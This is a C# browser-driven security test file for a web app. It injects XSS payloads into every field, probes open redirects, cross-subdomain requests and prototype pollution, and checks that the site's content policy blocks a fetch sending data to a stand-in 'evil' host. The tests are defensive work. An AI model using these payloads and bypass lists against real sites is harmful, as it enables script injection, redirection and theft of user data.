using System.Net.Http.Json;
using System.Text.Json;
using System.Text.Json.Nodes;
using System.Text.RegularExpressions;
using BL.Suggestions;
using DTO;
using Enums;
using Microsoft.AspNetCore.Hosting;
using Microsoft.AspNetCore.Mvc.Testing;

namespace Maentl.Tests.Integration;

/// <summary>
/// Round 3 of the vulnerability plan, in a real browser with the real web app (Maentl.SPA/dist: run "npm run build"
/// first): text that is code in every field, addresses made to mislead, pages of another subdomain, and answers
/// made to change what every object in JavaScript has.
/// </summary>
[Collection(Alone.Name)]
public sealed partial class BrowserAttackTests(TestApp app) : IClassFixture<TestApp>
{
    private static CancellationToken Ct => TestContext.Current.CancellationToken;
    private const string Me = "browser@a.test";
    private const string Colleague = "colleague@a.test";

    private static readonly string Repository = FindRepository();
    internal static readonly string WebApp = Path.Combine(Repository, "Maentl.SPA", "dist");

    private static string FindRepository()
    {
        var root = new DirectoryInfo(AppContext.BaseDirectory);
        while (!File.Exists(Path.Combine(root.FullName, "Maentl.sln"))) root = root.Parent!;
        return root.FullName;
    }

    // ---------- The set-up ----------

    /// <summary>What every page gets before its own scripts: it counts requests, and notices when injected code runs.</summary>
    internal const string Watcher = """
        window.__hits = []; window.__refused = []; window.__errors = []; window.__asked = []; window.__busy = 0
        window.hit = (n) => window.__hits.push(String(n))
        window.confirm = (text) => { window.__asked.push(text); return false }
        window.alert = window.prompt = (text) => { window.__hits.push("dialog " + text) }
        document.addEventListener("securitypolicyviolation", (e) => window.__refused.push(e.violatedDirective + " " + e.blockedURI))
        window.addEventListener("error", (e) => { if (e.message) window.__errors.push(e.message) })
        const real = window.fetch
        window.fetch = async (...args) => { window.__busy++; try { return await real(...args) } finally { setTimeout(() => window.__busy--, 50) } }
        """;

    private async Task<(WebApplicationFactory<Program> Server, Chrome Browser, string Site)> OpenAsync(string extra = "", bool withoutPolicy = false)
    {
        app.SkipIfUnavailable();
        Assert.SkipUnless(File.Exists(Path.Combine(WebApp, "index.html")), "The web app is not built: npm run build in Maentl.SPA.");
        Assert.SkipUnless(Chrome.Installed is not null, "Chrome or Edge is not installed.");
        var server = app.Factory.WithWebHostBuilder(b => b.UseWebRoot(WebApp).UseSetting("AllowedHosts", "app.midiora.test").UseUrls("https://127.0.0.1:0")
            .UseSetting("Kestrel:Certificates:Default:Path", app.KeyCertificate.Path).UseSetting("Kestrel:Certificates:Default:Password", app.KeyCertificate.Password));
        server.UseKestrel(0);
        server.StartServer();
        var browser = await Chrome.StartAsync();
        await browser.SendAsync("Page.addScriptToEvaluateOnNewDocument", new() { ["source"] = Watcher + "\n" + extra });
        if (withoutPolicy) await browser.SendAsync("Page.setBypassCSP", new() { ["enabled"] = true });
        return (server, browser, $"https://app.midiora.test:{server.ClientOptions.BaseAddress.Port}");
    }

    /// <summary>Until the page has nothing left to load.</summary>
    internal static async Task SettleAsync(Chrome browser)
    {
        var calm = 0;
        for (var i = 0; i < 200 && calm < 4; i++)
        {
            await Task.Delay(75, Ct);
            var busy = await browser.RunAsync("document.readyState !== 'complete' || window.__busy > 0 || !!document.querySelector('.animate-spin')");
            calm = busy.ValueKind == JsonValueKind.False ? calm + 1 : 0;
        }
    }

    private async Task SignInAsync(Chrome browser, string site, string email)
    {
        await browser.GoAsync(site + "/login");
        await SettleAsync(browser);
        var result = await browser.RunAsync($$"""
            (async () => {
              const post = (url, body) => fetch(url, { method: "POST", headers: { "Content-Type": "application/json", "X-CSRF": "1" }, body: JSON.stringify(body) })
              await post("/bff/login", { email: "{{email}}", password: "{{TestApp.Password}}" })
              return (await post("/bff/login/mfa", { code: "{{await app.CurrentTotpAsync(email)}}" })).status
            })()
            """);
        Assert.Equal("200", result.ToString());
    }

    [GeneratedRegex("path(?:: |=)\"(/[^\"*]*)\"", RegexOptions.None, RegexTimeout.Milliseconds)]
    private static partial Regex PagePath();

    /// <summary>Every page of the web app, read from its own source, so a new page is attacked too.</summary>
    private static List<string> Pages()
    {
        var pages = new[] { "src/routes/index.tsx", "src/lib/pages.ts" }.SelectMany(f => PagePath().Matches(File.ReadAllText(Path.Combine(Repository, "Maentl.SPA", f))))
            .Select(m => m.Groups[1].Value).Distinct().ToList();
        Assert.True(pages.Count >= 28, $"Only {pages.Count} pages found: the search itself is broken.");
        return pages;
    }

    // ---------- Text that is code ----------

    private readonly Dictionary<int, string> _fields = [];

    /// <summary>Text that breaks out of an attribute and runs when it becomes HTML. Each field has its own number.</summary>
    private string Code(string field)
    {
        var n = 100 + _fields.Count;
        _fields[n] = field;
        return $"F{n}\"'><img src=x onerror=hit({n})>";
    }

    private static Task<HttpResponseMessage> PostAsync(HttpClient client, string url, object? body = null) => client.PostAsJsonAsync(url, body ?? new { }, Ct);

    private static async Task<JsonElement> JsonAsync(Task<HttpResponseMessage> sent)
    {
        using var response = await sent;
        Assert.True(response.IsSuccessStatusCode, $"{response.RequestMessage?.RequestUri}: {(int)response.StatusCode} {await response.Content.ReadAsStringAsync(Ct)}");
        var text = await response.Content.ReadAsStringAsync(Ct);
        return text.Length == 0 ? default : JsonSerializer.Deserialize<JsonElement>(text);
    }

    private static Guid Id(JsonElement body) => body.GetProperty("id").GetGuid();

    /// <summary>Someone with every role, so every page opens. The tests share them, in any order.</summary>
    private async Task<Guid> EnsureMeAsync()
    {
        if (await app.ScalarAsync<long>($"SELECT count(*) FROM \"AspNetUsers\" WHERE \"Email\" = '{Me}'") == 0)
            await app.AddUserAsync(Me, UserRole.Consultant, UserRole.Assistant, UserRole.Manager, UserRole.Partner, UserRole.Admin);
        return await app.UserIdAsync(Me);
    }

    private async Task FillAsync()
    {
        var myId = await EnsureMeAsync();
        var otherId = await app.AddUserAsync(Colleague, UserRole.Consultant);
        async Task Name(string table, string column, Guid id, string text) =>
            await app.ScalarAsync<int>($"UPDATE \"{table}\" SET \"{column}\" = '{text.Replace("'", "''")}' WHERE \"Id\" = '{id}' RETURNING 1");
        await Name("AspNetUsers", "DisplayName", myId, Code("own name"));
        await Name("Tenants", "Name", TestApp.FirmA, Code("firm name"));
        var me = await app.SignInAsync(Me);
        var other = await app.SignInAsync(Colleague);

        await JsonAsync(PostAsync(me, "/api/users", new { email = Colleague, displayName = Code("name of a colleague"), roles = new[] { "Consultant" } }));
        var client = Id(await JsonAsync(PostAsync(me, "/api/clients", new { clientNumber = "X1", name = Code("client"), contacts = new[] { new { name = Code("contact") } } })));
        var service = Id(await JsonAsync(PostAsync(me, "/api/service-types", new { name = Code("service"), standardMinutes = 60, chargeBasis = "Hourly", hourlyRate = 100 })));
        await JsonAsync(PostAsync(me, "/api/service-types", new { name = Code("internal category"), standardMinutes = 60, chargeBasis = "Hourly", isInternal = true }));
        var dossier = Id(await JsonAsync(PostAsync(me, "/api/dossiers", new { clientId = client, serviceTypeId = service, taxYear = 2025, chargeBasis = "Hourly", status = "InProgress", notes = Code("dossier notes") })));
        await JsonAsync(PostAsync(me, "/api/teams", new { name = Code("team"), members = new[] { new { userId = otherId, isLead = false } } }));

        var today = FirmClock.Today;
        async Task<Guid> Entry(HttpClient who, string? text, bool confirm)
        {
            var id = Id(await JsonAsync(PostAsync(who, "/api/time-entries", new { dossierId = dossier, workDate = today, actualMinutes = 30, chargeBasis = "Hourly", isBillable = true, description = text })));
            if (confirm) await JsonAsync(PostAsync(who, $"/api/time-entries/{id}/confirm"));
            return id;
        }
        await Entry(me, Code("description of a draft"), confirm: false);
        await Entry(other, Code("description of a colleague's time"), confirm: true);
        var returned = await Entry(me, null, confirm: true);
        await JsonAsync(PostAsync(await app.SignInAsync(TestApp.PaulaA), "/api/time-entries/return", new { ids = new[] { returned }, note = Code("note with returned time") }));

        // Two captured blocks yesterday: the first becomes time, the second stays in the inbox.
        var day = today.AddDays(-1);
        var nine = FirmClock.Day(day).From.AddHours(9);
        await JsonAsync(PostAsync(me, "/api/ingest/activities", new
        {
            activities = new object[]
            {
                new { source = "Desktop", startedAt = nine, endedAt = nine.AddMinutes(40), app = Code("program"), title = Code("window title"), reference = Code("file or address"), signals = new[] { "name:" + Code("signal") } },
                new { source = "Desktop", startedAt = nine.AddHours(3), endedAt = nine.AddHours(4), app = "WINWORD", title = Code("title of the second window"), signals = new[] { "client:X1" } },
            },
        }));
        await JsonAsync(PostAsync(me, $"/api/suggestions/build?day={day:yyyy-MM-dd}"));

        var code = (await JsonAsync(PostAsync(me, "/api/devices/enrolment-codes"))).GetProperty("code").GetString();
        await JsonAsync(PostAsync(app.CreateClient(), "/api/devices/enrol", new { code, name = Code("device"), kind = "Desktop", platform = Code("system of a device") }));
        var options = await JsonAsync(PostAsync(me, "/bff/passkeys/options"));
        await JsonAsync(PostAsync(me, "/bff/passkeys", new { name = "P\"'><img src=x>", credential = new SoftwarePasskey().Create(options) }));
        await JsonAsync(me.PutAsJsonAsync($"/api/clients/{client}", new { clientNumber = "X1", name = Code("client, changed"), contacts = new[] { new { name = Code("contact, changed") } } }, Ct));
    }

    /// <summary>Everything a person could read on the page, also in fields and tooltips.</summary>
    private const string AllText = """
        document.body.innerText + "\n" + document.title + "\n" + (window.__asked ?? []).join("\n") + "\n"
          + [...document.querySelectorAll("*")].flatMap((e) => [e.value, e.title, e.getAttribute("aria-label"), e.placeholder]).filter((t) => typeof t === "string").join("\n")
        """;

    /// <summary>Did text become something else: an element, an event handler, a link that runs?</summary>
    private const string Became = """
        [...window.__hits.map((h) => "ran: " + h),
         ...[...document.querySelectorAll("img[src='x'],iframe,object,embed,base,[srcdoc],script:not([src])")].map((e) => "element: " + e.outerHTML.slice(0, 200)),
         ...[...document.querySelectorAll("*")].flatMap((e) => [...e.attributes].filter((a) => /^on/i.test(a.name) || /^\s*(javascript|data|vbscript):/i.test(a.value) && /^(href|src|action|formaction|xlink:href)$/i.test(a.name) && !/^data:image\//.test(a.value)).map((a) => "attribute: " + a.name + "=" + a.value.slice(0, 100)))]
        """;

    private const string Openers = """
        [...document.querySelectorAll("main button, main [role=combobox], header button, main summary")]
          .filter((b) => !b.disabled && (b.getAttribute("role") === "combobox" || /^(edit|new|add|import|details|show|why|split|create|correct|compare|check|previous|return|more|delete|remove|revoke|deactivate|reset|close)/i.test((b.getAttribute("aria-label") ?? b.innerText).trim())))
        """;

    [Fact]
    public async Task Text_that_is_code_stays_text_on_every_page()
    {
        // Without the site's own security policy, so that this tests the pages themselves and not the safety net.
        var (server, browser, site) = await OpenAsync(withoutPolicy: true);
        await using var _ = server;
        await using var __ = browser;
        await FillAsync();
        await SignInAsync(browser, site, Me);

        // The check works: the same text as HTML does run.
        await browser.RunAsync("{ const d = document.createElement('div'); d.innerHTML = `F1\"'><img src=x onerror=hit(1)>`; document.body.append(d) }");
        await Task.Delay(500, Ct);
        Assert.Contains("ran: 1", (await browser.RunAsync(Became)).ToString());

        var files = new List<string>();
        string Csv(string text) { var path = Path.GetTempFileName(); var csv = Path.ChangeExtension(path, ".csv"); File.Move(path, csv); File.WriteAllText(csv, text); files.Add(csv); return csv; }
        // Quotes doubled: one cell, whatever is in it.
        string Cell(string field) => "\"" + Code(field).Replace("\"", "\"\"") + "\"";
        var clientFile = Csv($"klantnummer;naam;{Cell("heading of an imported column")}\r\n{Cell("client number in an import")};{Cell("name in an import")};x\r\nX9;;x\r\n");
        var notesFile = Csv($"datum;van;tot;klant;wat\r\n{FirmClock.Today.AddDays(-1):dd-MM-yyyy};9:00;9:40;X1;{Cell("own note")}\r\n{Cell("date in a note")};1;2;3;4\r\n");

        var wrong = new List<string>();
        var seen = new HashSet<int>();
        var clicked = 0;
        async Task LookAsync(string where)
        {
            foreach (var became in (await browser.RunAsync(Became)).EnumerateArray()) wrong.Add($"{where}: {became}");
            var text = (await browser.RunAsync(AllText)).GetString()!;
            foreach (var n in _fields.Keys.Where(n => text.Contains($"F{n}\"'><img src=x onerror=hit({n})>"))) seen.Add(n);
        }
        try
        {
            foreach (var page in Pages())
            {
                await browser.GoAsync(site + page);
                await SettleAsync(browser);
                await LookAsync(page);
                var file = page switch { "/clients" => clientFile, "/account/accuracy" => notesFile, _ => null };
                if (file is not null)
                {
                    if (page == "/clients") await browser.RunAsync("[...document.querySelectorAll('main button')].find((b) => /import/i.test(b.innerText)).click()");
                    await Task.Delay(200, Ct);
                    await browser.ChooseFileAsync("input[type=file]", file);
                    await Task.Delay(200, Ct);
                    await browser.RunAsync("[...document.querySelectorAll('main button')].find((b) => /^(check file|compare)/i.test(b.innerText.trim())).click()");
                    await SettleAsync(browser);
                    await LookAsync(page + " with a file");
                }
                // Forms, details and pick lists. Asked "are you sure?", the watcher says no.
                for (var i = 0; i < 40; i++)
                {
                    var name = await browser.RunAsync($"(() => {{ const b = {Openers}[{i}]; if (!b) return null; b.focus(); b.click(); return (b.getAttribute('aria-label') ?? b.innerText ?? b.tagName).trim().slice(0, 60) }})()");
                    if (name.ValueKind != JsonValueKind.String) break;
                    clicked++;
                    await SettleAsync(browser);
                    await LookAsync($"{page} after \"{name}\"");
                    if ((await browser.RunAsync("location.pathname")).GetString() != new Uri(site + page).AbsolutePath && i > 0) { await browser.GoAsync(site + page); await SettleAsync(browser); }
                }
            }
        }
        finally { files.ForEach(File.Delete); }

        Assert.True(wrong.Count == 0, string.Join("\n", wrong.Distinct()));
        Assert.True(clicked > 60, $"Only {clicked} things opened.");
        // Shown somewhere, so really tried. What no page shows is listed here with the reason.
        // Signals only steer the suggestion; the import and the notes name the row that is wrong, not what is in it.
        Assert.Equal("date in a note; name in an import; signal", string.Join("; ", _fields.Where(f => !seen.Contains(f.Key)).Select(f => f.Value).Order()));
    }

    // ---------- The safety net ----------

    [Fact]
    public async Task The_policy_stops_code_even_when_a_page_would_make_a_mistake()
    {
        var (server, browser, site) = await OpenAsync();
        await using var _ = server;
        await using var __ = browser;
        await browser.GoAsync(site + "/login");
        await SettleAsync(browser);
        Assert.Equal("[]", (await browser.RunAsync("window.__refused")).ToString()); // our own page needs nothing it refuses

        var attacks = new Dictionary<string, string>
        {
            ["HTML from text"] = "document.body.innerHTML = '<img src=x onerror=hit(1)>'",
            ["HTML added"] = "document.body.insertAdjacentHTML('beforeend', '<img src=x onerror=hit(2)>')",
            ["script with text"] = "{ const s = document.createElement('script'); s.textContent = 'hit(3)'; document.body.append(s) }",
            ["script from elsewhere"] = "{ const s = document.createElement('script'); s.src = 'https://evil.midiora.test/x.js'; document.body.append(s) }",
            ["handler attribute"] = "{ const b = document.createElement('button'); b.setAttribute('onclick', 'hit(5)'); document.body.append(b); b.click() }",
            ["timer with text"] = "setTimeout('hit(6)', 0)",
            ["document.write"] = "document.write('<script>hit(7)</script>')",
            ["frame with HTML"] = "{ const f = document.createElement('iframe'); f.srcdoc = '<script>parent.hit(8)</script>'; document.body.append(f) }",
            ["javascript: link"] = "{ const a = document.createElement('a'); a.href = 'javascript:hit(9)'; document.body.append(a); a.click() }",
            ["a policy of its own"] = "trustedTypes.createPolicy('default', { createHTML: (t) => t, createScript: (t) => t, createScriptURL: (t) => t })",
        };
        foreach (var attack in attacks.Values) await browser.RunAsync(attack);
        await Task.Delay(1000, Ct);
        Assert.Equal("[]", (await browser.RunAsync("window.__hits")).ToString());
        Assert.StartsWith("failed", (await browser.RunAsync("new Function('return 1')()")).GetString()); // eval, as a script of the page would

        // Data cannot be carried off, and the page cannot be put in a frame.
        var port = new Uri(site).Port;
        Assert.StartsWith("failed", (await browser.RunAsync($"fetch('https://evil.midiora.test:{port}/?stolen', {{ mode: 'no-cors' }}).then(() => 'sent')")).GetString());
        Assert.True((await browser.RunAsync("window.__refused")).GetArrayLength() >= 3);
    }

    // ---------- Addresses ----------

    [Fact]
    public async Task No_address_leads_away_from_midiora_or_runs_anything()
    {
        var (server, browser, site) = await OpenAsync(withoutPolicy: true);
        await using var _ = server;
        await using var __ = browser;
        await EnsureMeAsync();

        const string evil = "evil.midiora.test";
        const string code = "\"'><img src=x onerror=hit(1)>";
        var token = new string('A', 40);
        string[] returns = [$"https://{evil}", $"//{evil}", $"///{evil}", $"/\\{evil}", $"\\\\{evil}", $"/\t/{evil}", $"/\n/{evil}", $"/.//{evil}", $"/x/..//{evil}", "javascript:hit(2)", "java\tscript:hit(2)", "data:text/html,<script>hit(3)</script>", $"/%2f{evil}", $"/%5c{evil}", $"https:{evil}", $"/@{evil}", code];
        var addresses = returns.Select(r => "/login?returnUrl=" + Uri.EscapeDataString(r))
            .Concat(returns.Select(r => "/login?returnUrl=/inbox&returnUrl=" + Uri.EscapeDataString(r)))
            .Concat(new[] { "/invitation", "/microsoft365", "/microsoft365/approved", "/login", "/mfa-setup", "/approvals", "/people", "/inbox", "/nothing" }.SelectMany(p => new[]
            {
                $"{p}#{code}", $"{p}#{Uri.EscapeDataString(code)}", $"{p}?error={Uri.EscapeDataString(code)}&error_description={Uri.EscapeDataString(code)}", $"{p}#error={Uri.EscapeDataString(code)}&error_description={Uri.EscapeDataString(code)}",
                $"{p}#code={Uri.EscapeDataString(code)}&state={Uri.EscapeDataString(code)}", $"{p}#{Guid.Empty}.{token}", $"{p}#{Guid.Empty}.%E0%A4%A{token}", $"{p}?user={Uri.EscapeDataString(code)}&from=2026-01-01&to=2026-01-02",
                $"{p}?__proto__[polluted]=yes&constructor[prototype][polluted]=yes#__proto__[polluted]=yes&__proto__.polluted=yes",
            }))
            .Concat([$"//{evil}/", $"/.//{evil}/", $"/\\{evil}", $"/%2f%2f{evil}", $"/{Uri.EscapeDataString(code)}", "/javascript:hit(4)", "/people/..//" + evil]).ToList();

        var wrong = new List<string>();
        var errors = 0;
        foreach (var signedIn in new[] { false, true })
        {
            if (signedIn) await SignInAsync(browser, site, Me);
            foreach (var address in addresses)
            {
                await browser.GoAsync(site + address);
                await SettleAsync(browser);
                var end = (await browser.AddressAsync()).GetLeftPart(UriPartial.Authority);
                if ((await browser.RunAsync("location.protocol")).GetString() == "chrome-error:")
                {
                    // Our server had no page for it (an odd address with a dot in it): an error, and still our own address.
                    if (end != site) wrong.Add($"signed in {signedIn} {address}: an error at {end}");
                    errors++;
                    continue;
                }
                if (end != site) wrong.Add($"signed in {signedIn} {address}: ended at {end}");
                foreach (var became in (await browser.RunAsync(Became)).EnumerateArray()) wrong.Add($"signed in {signedIn} {address}: {became}");
                if ((await browser.RunAsync("({}).polluted ?? null")).ValueKind != JsonValueKind.Null) wrong.Add($"signed in {signedIn} {address}: polluted");
                if ((await browser.RunAsync("document.getElementById('root')?.innerText.trim().length > 0")).ValueKind != JsonValueKind.True) wrong.Add($"signed in {signedIn} {address}: an empty page");
            }
        }
        Assert.True(wrong.Count == 0, string.Join("\n", wrong));

        Assert.True(errors < 10, $"{errors} of {addresses.Count * 2} addresses gave an error page: too few were really tried.");

        // A key in the address does not stay there, for the next person to find in the history.
        await browser.GoAsync($"{site}/invitation#{Guid.Empty}.{token}");
        await SettleAsync(browser);
        Assert.DoesNotContain(token, (await browser.RunAsync("location.href")).GetString());
    }

    // ---------- Another subdomain ----------

    [Fact]
    public async Task A_page_on_another_subdomain_cannot_listen_read_or_change()
    {
        var (server, browser, site) = await OpenAsync();
        await using var _ = server;
        await using var __ = browser;
        await EnsureMeAsync();
        await SignInAsync(browser, site, Me);
        var listen = $"new Promise((done) => {{ const s = new WebSocket('{site.Replace("https", "wss")}/hubs/work'); s.onopen = () => done('open'); s.onerror = () => done('refused') }})";
        var read = $"fetch('{site}/bff/user', {{ credentials: 'include' }}).then((r) => r.text())";
        var change = $"fetch('{site}/api/firm/settings', {{ method: 'PUT', credentials: 'include', headers: {{ 'X-CSRF': '1', 'Content-Type': 'application/json' }}, body: '{{\"activityRetentionDays\":7}}' }}).then((r) => 'sent ' + r.status)";
        Assert.Equal("open", (await browser.RunAsync(listen)).GetString());
        Assert.Contains(Me, (await browser.RunAsync(read)).GetString());

        // The server knows no such name and answers with an error page: a page of that subdomain all the same.
        await browser.GoAsync(site.Replace("app.", "evil."));
        await Task.Delay(500, Ct);
        Assert.StartsWith("https://evil.midiora.test", (await browser.RunAsync("location.origin")).GetString());
        // It is close enough for the browser to send the session along: this is what F7 was about.
        Assert.StartsWith("failed", (await browser.RunAsync(read)).GetString());
        Assert.StartsWith("failed", (await browser.RunAsync(change)).GetString());
        Assert.Equal("refused", (await browser.RunAsync(listen)).GetString());
        Assert.Equal(60, await app.ScalarAsync<int>($"SELECT \"ActivityRetentionDays\" FROM \"Tenants\" WHERE \"Id\" = '{TestApp.FirmA}'"));

        // Without scripts of ours: a form that sends itself.
        await browser.RunAsync($"{{ const f = document.createElement('form'); f.method = 'post'; f.action = '{site}/bff/logout'; document.body.append(f); f.submit() }}");
        await Task.Delay(700, Ct);
        await browser.GoAsync(site + "/login");
        await SettleAsync(browser);
        Assert.Contains(Me, (await browser.RunAsync(read)).GetString()); // still signed in
    }

    // ---------- Prototype pollution ----------

    /// <summary>Every object in every answer also has __proto__ and constructor.prototype with something in it.</summary>
    private const string Poison = """
        const spoil = (v) => Array.isArray(v) ? "[" + v.map(spoil).join(",") + "]"
          : v && typeof v === "object" ? '{"__proto__":{"polluted":"yes"},"constructor":{"prototype":{"polluted":"yes"}}' + Object.entries(v).map(([k, x]) => "," + JSON.stringify(k) + ":" + spoil(x)).join("") + "}"
          : JSON.stringify(v)
        window.__spoiled = 0
        const json = Response.prototype.json, text = Response.prototype.text
        Response.prototype.json = async function () { window.__spoiled++; return JSON.parse(spoil(await json.call(this))) }
        Response.prototype.text = async function () { const t = await text.call(this); try { const s = spoil(JSON.parse(t)); window.__spoiled++; return s } catch { return t } }
        """;

    [Fact]
    public async Task Answers_cannot_change_what_every_object_has()
    {
        var (server, browser, site) = await OpenAsync(Poison);
        await using var _ = server;
        await using var __ = browser;
        await EnsureMeAsync();
        await SignInAsync(browser, site, Me);

        const string polluted = "[...new Set([({}).polluted, [].polluted, (() => 0).polluted].filter(Boolean)), ...Object.keys(Object.prototype)]";
        await browser.RunAsync("Object.prototype.test = 1");
        Assert.Equal("[\"test\"]", (await browser.RunAsync(polluted)).ToString()); // the check works

        var wrong = new List<string>();
        var spoiled = 0;
        foreach (var page in Pages())
        {
            await browser.GoAsync(site + page);
            await SettleAsync(browser);
            for (var i = 0; i < 6; i++)
            {
                if ((await browser.RunAsync($"(() => {{ const b = {Openers}[{i}]; b?.click(); return !!b }})()")).ValueKind != JsonValueKind.True) break;
                await SettleAsync(browser);
            }
            if ((await browser.RunAsync(polluted)) is { } found && found.ToString() != "[]") wrong.Add($"{page}: {found}");
            if ((await browser.RunAsync("document.getElementById('root')?.innerText.trim().length > 0")).ValueKind != JsonValueKind.True) wrong.Add($"{page}: an empty page. {await browser.RunAsync("window.__errors")}");
            spoiled += (await browser.RunAsync("window.__spoiled")).GetInt32();
        }
        Assert.Empty(wrong);
        Assert.True(spoiled > 50, $"Only {spoiled} answers were spoiled.");
    }
}
